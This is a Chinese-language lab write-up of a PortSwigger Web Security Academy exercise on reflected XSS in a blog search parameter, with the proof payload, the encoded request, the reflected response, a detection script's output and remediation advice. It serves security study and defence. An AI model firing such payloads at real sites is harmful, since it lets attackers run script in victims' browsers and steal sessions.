# 攻擊報告 — Reflected XSS into HTML context with nothing encoded

## 基本資訊

| 項目 | 內容 |
|------|------|
| **漏洞類型** | Reflected XSS (跨站腳本攻擊 — 反射型) |
| **漏洞等級** | 中高風險 (CVSS v3: 6.1) |
| **影響範圍** | 搜尋功能 (`/?search=`) |
| **測試平台** | PortSwigger Web Security Academy |
| **難度** | APPRENTICE |
| **CWE** | CWE-79: Improper Neutralization of Input During Web Page Generation |

---

## 漏洞描述

目標應用程式的搜尋功能將使用者輸入的查詢字串直接嵌入 HTML 回應，**未對特殊字元（`<`, `>` 等）進行任何編碼或過濾**。

攻擊者可構造包含惡意 JavaScript 的 URL，誘使受害者點擊後，腳本在受害者瀏覽器中執行，達成：
- 竊取 Cookie / Session Token
- 偽造頁面內容（釣魚攻擊）
- 重導向至惡意網站
- 執行任意瀏覽器端操作

---

## 漏洞發現過程

### 1. 功能觀察

訪問首頁，發現搜尋表單：

```html
<form action="/" method="GET">
    <input type="text" placeholder="Search the blog..." name="search">
    <button type="submit">Search</button>
</form>
```

搜尋結果頁 URL 格式：`/?search=<使用者輸入>`

### 2. 初步測試

輸入普通關鍵字 `test`，觀察回應中是否原樣出現：

```
GET /?search=test HTTP/1.1
```

回應 body 中找到：
```html
<h1>0 search results for 'test'</h1>
```

確認輸入被直接嵌入 HTML，**未經處理**。

### 3. XSS Payload 注入

構造 Payload：

```html
<script>alert(document.domain)</script>
```

請求：

```
GET /?search=%3Cscript%3Ealert%28document.domain%29%3C%2Fscript%3E HTTP/1.1
Host: 0aa8003c03bf086080310864006d0059.web-security-academy.net
```

### 4. 回應分析

HTTP 狀態碼：**200 OK**

回應 body 片段（關鍵部分）：

```html
<h1>0 search results for '<script>alert(document.domain)</script>'</h1>
```

**Payload 未經任何編碼，直接嵌入 HTML 回應中。**

瀏覽器解析此 HTML 時，`<script>` 標籤被執行，彈出包含 `document.domain` 值的 `alert` 對話框。

---

## 攻擊向量

```
攻擊者構造惡意 URL
        ↓
https://victim-site.com/?search=<script>攻擊程式碼</script>
        ↓
誘使受害者點擊（釣魚信件、社交工程）
        ↓
受害者瀏覽器向伺服器發送含 Payload 的 GET 請求
        ↓
伺服器將 Payload 原封不動嵌入 HTML 回應
        ↓
受害者瀏覽器解析並執行惡意 JavaScript
        ↓
攻擊成功（Cookie 竊取 / 頁面操控 / 重導向等）
```

---

## 自動化檢測結果

使用 `xss_lab1.py` 腳本進行自動化驗證：

```
============================================================
XSS 反射檢測 — Reflected XSS (HTML context, no encoding)
============================================================
目標 URL : https://0aa8003c03bf086080310864006d0059.web-security-academy.net/
Payload  : <script>alert(document.domain)</script>
請求 URL : https://0aa8003c03bf086080310864006d0059.web-security-academy.net/?search=%3Cscript%3Ealert%28document.domain%29%3C%2Fscript%3E
------------------------------------------------------------
HTTP 狀態碼 : 200

[漏洞確認] 回應中發現未編碼的 Payload！存在 Reflected XSS 漏洞：
       <script>alert(document.domain)</script>

結論：✅ XSS Payload 被直接反射回前端，未進行任何編碼或過濾。
     攻擊者可藉此在受害者瀏覽器中執行任意 JavaScript。
```

---

## 修補建議

### 立即修補（伺服器端輸出編碼）

在將使用者輸入嵌入 HTML 前，進行 HTML 實體編碼：

| 原字元 | 編碼後 |
|--------|--------|
| `<` | `&lt;` |
| `>` | `&gt;` |
| `"` | `&quot;` |
| `'` | `&#x27;` |
| `&` | `&amp;` |

**Python 範例（使用內建 `html` 模組）：**

```python
import html
safe_output = html.escape(user_input)
# <script>alert(1)</script> → &lt;script&gt;alert(1)&lt;/script&gt;
```

### 縱深防禦措施

1. **Content Security Policy (CSP)**：限制腳本執行來源
   ```http
   Content-Security-Policy: default-src 'self'; script-src 'self'
   ```

2. **HttpOnly Cookie**：防止 JavaScript 讀取 Session Cookie
   ```http
   Set-Cookie: session=xxx; HttpOnly; Secure
   ```

3. **輸入驗證**：在應用層拒絕不合法的輸入格式

4. **Web Application Firewall (WAF)**：過濾已知 XSS 模式

---

## 結論

此漏洞屬於最基礎的反射型 XSS，成因為**完全缺乏輸出編碼**。修補方式明確且成本極低（一行 `html.escape()` 即可解決），建議立即修補。

> ⚠️ 本報告僅供資安學習與授權滲透測試使用。請勿將上述技術用於未經授權的系統。
